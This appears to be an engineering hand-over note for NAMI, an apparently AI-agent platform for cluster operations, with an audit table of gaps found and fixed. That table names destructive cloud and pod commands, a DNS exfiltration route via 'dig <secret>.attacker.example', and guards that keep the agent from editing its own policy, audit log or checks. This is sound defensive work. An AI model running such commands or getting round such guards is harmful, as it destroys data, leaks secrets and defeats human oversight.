# NAMI engineering progress

Written so work can resume after an interruption: what is done, what is in flight, what is blocked, what was decided and why, what to do next. Dates are 2026-12-04/05 (one long working session).

## Phases of the knowledge mission, and where each stands

| Phase | State | Evidence |
|---|---|---|
| 1. Investigate the existing architecture | **done** | NAMI_KNOWLEDGE_ARCHITECTURE.md, NAMI_DATA_MODEL.md (from the live schema) |
| 2. Ecosystem research | **partial, honestly scoped** | NAMI_ENGINEERING_SOURCES.md: 8 sources with the depth each was read to; one read at source level (REA). The long list of technologies in the mission was **not** researched and is not listed as if it were |
| 3. Knowledge model design | **partial** | findings, dataset versions, declared intent added; episodic and semantic memory already existed; procedural (runbooks) and decision memory **not built** |
| 4. Medallion improvements | **partial** | silver ages, review queue, dataset snapshots; no incremental ingestion, no contradiction detection among notes, no `rejected/deprecated` on notes (only on findings) |
| 5. Retrieval | **not extended** | NAMI_RETRIEVAL_ARCHITECTURE.md says why: nothing is confirmed, so quality cannot be measured; the real memory has no vectors at all |
| 6. Cross-agent knowledge | **built, one run of evidence pending** | `finding` tool, prompts, `delegation-guard`; scenario 50 reads the run's own database |
| 7. Engineering intelligence | **partial** | recent changes from managedFields, retry classes; no learning loop from outcomes |
| 8. Dataset versioning and evaluation | **done at a basic level** | `dataset.ts`; evals with failure kinds, controls, mutation testing |
| 9. Security and private deployment | **partial** | private mode (checks, unit-tested); no tenant isolation, RBAC, encryption at rest: stated in the security document |
| 10. Continuous improvement | ongoing | ROADMAP.md |

## Done in this session (all committed and pushed unless noted)

Product behaviour: routing by a model with a toast, forced delegation after a handover, a namespace sweep tool, guards for context / undo / outcome / intent / private mode, compact tool blocks and a subagent strip in the TUI, the selected agent following a routed message, the session epilogue restored, a sidebar line saying what protects a production-looking cluster.

Measurement: scenarios scored on cluster state, four stands of faults (24 scenarios on them), `RUNS=k`, per-run time/tokens/cost, failure kinds, a control that must fail everything, mutation testing, an architecture test, `doctor`.

Memory: review queue, silver ageing, dataset versions, structured findings.

Documents: the nine required ones (this folder), `EVALS.md`, `SAFETY.md`, `ROADMAP.md`, `README.md`.

## Decisions and the reasons

| Decision | Reason |
|---|---|
| Keep the existing medallion store, add tables beside it | it works and its confirmation rule is the point; a rewrite would risk the 20 incidents and 37 notes already there |
| Findings get their own table with CHECK constraints and boundary validation | "no uncontrolled JSON blobs": the evidence JSON is validated field by field before it is stored |
| A model cannot set `validated`, anywhere | model confidence is not correctness; only a person confirms |
| Private mode is checks, not a sandbox, and says so | claiming isolation that is not there is worse than none |
| Retrieval was not extended | without labelled queries any new strategy is optimisation of an unmeasured thing |
| The reference repository was used for engineering patterns only | it is a reverse-engineering MCP server, not an agent platform; orchestration questions have no answer there |
| Scoring tests substance, not vocabulary | four "agent failures" were the scoring's narrow word lists |

## Blockers (genuine)

- **Git over SSH** is refused (`Permission denied (publickey)`) on this machine; pushes use HTTPS through `gh`. Needs the user's key.
- **Nothing in the memory is confirmed**; the review queue needs a person. Until then retrieval cannot be evaluated and `from-gold.ts` produces nothing.
- No cluster other than the local kind one, and one model, were available: results are pilots on one setup.

## Assumptions made (no one to ask)

- Authorization to change the user's data was read as covering additive changes (two new tables in the incident database: `dataset_version`, `dataset_manifest`; `finding` is created lazily). No record was edited or deleted; no note was confirmed.
- The production-looking context (`prod-sim`, a real EKS) was never mutated; every cluster command in evals names `kind-hm-demo`.

## Next actions, in order

1. A person runs `bun brain/script/review.ts` (confirm or drop 17 incidents and 37 notes).
2. Label queries from the confirmed ones; record recall@3 and the share of answers citing a stale record; only then consider a reranker or knowledge vectors.
3. A per-call result budget (the reference project's `agentResultBudget`).
4. Declare retry classes in the `brain` tools' errors instead of reading them from text.
5. `RUNS=3` on the long scenarios; a second model and a second cluster.
6. Webhook and ConfigMap analyzers in the sweep; stands from k8s.af (a failing admission webhook, IP exhaustion, kube-proxy skew).
7. A task id passed through `task` so findings are scoped to one task rather than a time window.
8. Runbook (procedural) and decision memory: only if a scenario shows the lack costs something.

## External audit, 2026-12-05: what was claimed, what was checked, what was done

A second reviewer read the diagrams and then the code and listed gaps. Each claim was re-checked against the code before anything was changed; the ones that were wrong are listed too.

| Claim | Checked | Result |
|---|---|---|
| The line "no changes" under a report can be false: `aws terminate-instances`, `rds delete-db-instance`, `gcloud delete`, `curl -X DELETE`, `kubectl exec ... kill 1`, `argocd sync`, scripts, SQL are not counted | ran `isChange` on 18 commands | **True, and worse**: the `write` and `edit` tools were counted as reads too. Fixed: `tool/_shared/changes.ts` (cloud CLIs, HTTP, exec, GitOps, `gh`, SQL, package managers), file tools counted by name, scripts reported as "ran a script (effect not visible)". `changes.test.ts` walks every verb. Mutation score of the file 20% -> 62% |
| The baseline policy lets `--profile acme-live` and `rds delete-db-instance` through, and `kubectl exec ... rm -rf` | read `policy.cloud-god.yaml` | **True** (the rule needed the word `prod`). Fixed: deletes denied in any environment; new rules for destructive commands in a pod, mutating HTTP, destructive SQL; every rule carries `examples` checked at load |
| Only bash is guarded; nothing protects `policy.yaml`, `audit.jsonl` or the guards from the agent | grepped `plugin/` | **True** (only `intent.yaml` was). Fixed: `self-guard` (policy, audit, protected-context settings, patrol state, the guards' code, the agent prompts nami loads). `NAMI_GUARD_EDIT=1` releases it |
| Patrol can leak through `dig <secret>.attacker.example`, `nslookup`, `git ls-remote <url>` | read `autopilot.ts` | **True** (a hypothesis from reading, not an attack that was run). Fixed: only cluster-internal names, no chosen server, no URL |
| Approval of changes is a prompt, not code | grepped for `change_plan` | **True**. Added `change-plan` + `plan-guard` + `script/plan.ts`, **opt-in** (`NAMI_REQUIRE_PLAN=1`); approval needs a TTY and the typed id. Not the default: see SAFETY.md |
| The audit trail can be rewritten | read `audit.ts` | **True**. Added a hash chain and the policy version per line; `script/audit-verify.ts` finds the line. Detects, does not prevent; head not anchored outside the machine |
| 22 of 38 scenarios have recorded runs; the first 16 never ran | read the results | **True**. 15 of those 16 were run on 2026-12-05 (7 need namespaces or credentials that do not exist here and were skipped by their own `requires`; 14 and 15 need AWS, which was torn down). Result: 7 passed, 2 failed, 5 skipped. Both failures were the scenarios, not the agent: **09** (injection) failed an answer that quoted the marker while refusing it (now it judges the reply line and the commands that ran), **02** named a tool that is switched off in every agent and so could not pass |
| Scoring works on substrings of prose | read `runner.ts` | **Partly true**; 09 is the proof. Not solved in general: most scenarios still use word groups. Scoring the structured VERDICT/CAUSE fields is open |
| Retrieval is lexical and Ukrainian does not find English notes | ran queries | **True**: a Ukrainian-only question returned nothing. Fixed with a word list; recall@3 on 20 questions went 15/20 -> 19/20 (tuned on that set, so a regression guard and not a quality claim) |
| `_backup` of 337 MB is in the tree | `du` | **Wrong place**: it is beside the repository (`~/s/hub/nami/_backup`, 322 MB), not in it, and `deploy.sh` does not ship it. But `.naki/` was **not ignored**: the audit trail could be committed or shipped. Fixed in `.gitignore` and `deploy.sh` |
| Three names (naki, hm, nami) in one product | not changed | **True and left**: renaming `~/.naki` and `HM_*` breaks existing setups, and was done on purpose before |
| Gold is empty, retrieval cannot be evaluated | doctor | **True, and not fixable by code**: only a person confirms |
| Only AWS; no GCP/Azure; no managed Prometheus auth | read `clouds.ts` | **True, not done** |
| One model, one cluster, pass^1 | results | **True**. `RUNS=3` on seven scenarios was started (see the evaluation report for the numbers when it ends); no second model yet |
| `REQUEST-PATH.md` is out of date about Cloud God's policy | read | **True**, corrected |
| The diagrams lag the code (no patrol, no Prometheus/Loki, no guard list) | read | **True**. Two diagrams added (guards, patrol); Prometheus/Loki are still not drawn |

Not verified by me: that qwen4-max is the limit (a stronger model was not run); the reviewer's remark that prompts cost 13-17 s per step by size (unmeasured here).
